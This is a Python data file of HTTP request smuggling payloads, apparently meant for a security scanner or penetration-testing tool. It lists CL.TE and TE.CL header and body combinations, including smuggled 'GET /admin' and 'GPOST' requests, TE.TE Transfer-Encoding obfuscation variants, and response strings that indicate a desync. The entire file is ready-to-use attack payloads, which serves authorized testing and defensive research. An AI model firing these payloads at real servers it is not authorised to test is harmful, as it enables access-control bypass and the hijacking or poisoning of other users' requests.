"""
HTTP Request Smuggling Payload Dataset
For authorized security testing only.
"""

# CL.TE smuggling payloads: Content-Length is used by front-end,
# Transfer-Encoding is used by back-end
CLTE_PAYLOADS = [
    {
        "name": "CL.TE Basic",
        "headers": {
            "Content-Length": "6",
            "Transfer-Encoding": "chunked",
        },
        "body": "0\r\n\r\nX",
    },
    {
        "name": "CL.TE with prefix",
        "headers": {
            "Content-Length": "13",
            "Transfer-Encoding": "chunked",
        },
        "body": "0\r\n\r\nSMUGGLED",
    },
    {
        "name": "CL.TE GET override",
        "headers": {
            "Content-Length": "30",
            "Transfer-Encoding": "chunked",
        },
        "body": "0\r\n\r\nGET /admin HTTP/1.1\r\n\r\n",
    },
]

# TE.CL smuggling payloads: Transfer-Encoding is used by front-end,
# Content-Length is used by back-end
TECL_PAYLOADS = [
    {
        "name": "TE.CL Basic",
        "headers": {
            "Transfer-Encoding": "chunked",
            "Content-Length": "3",
        },
        "body": "8\r\nSMUGGLED\r\n0\r\n\r\n",
    },
    {
        "name": "TE.CL with request",
        "headers": {
            "Transfer-Encoding": "chunked",
            "Content-Length": "4",
        },
        "body": "5c\r\nGPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n",
    },
]

# TE.TE obfuscation: Both use TE but with obfuscation to confuse one server
TETE_OBFUSCATION = [
    {"Transfer-Encoding": "chunked", "Transfer-encoding": "cow"},
    {"Transfer-Encoding": "chunked", "Transfer-Encoding ": "chunked"},
    {"Transfer-Encoding": " chunked"},
    {"Transfer-Encoding": "xchunked"},
    {"Transfer-Encoding": "chunked\r\nTransfer-Encoding: x"},
    {"Transfer-Encoding": "chunked;q=0"},
]

# Detection indicators
INDICATORS = [
    "HTTP/1.1 400",
    "HTTP/1.1 500",
    "connection reset",
    "timeout",
    "invalid request",
]
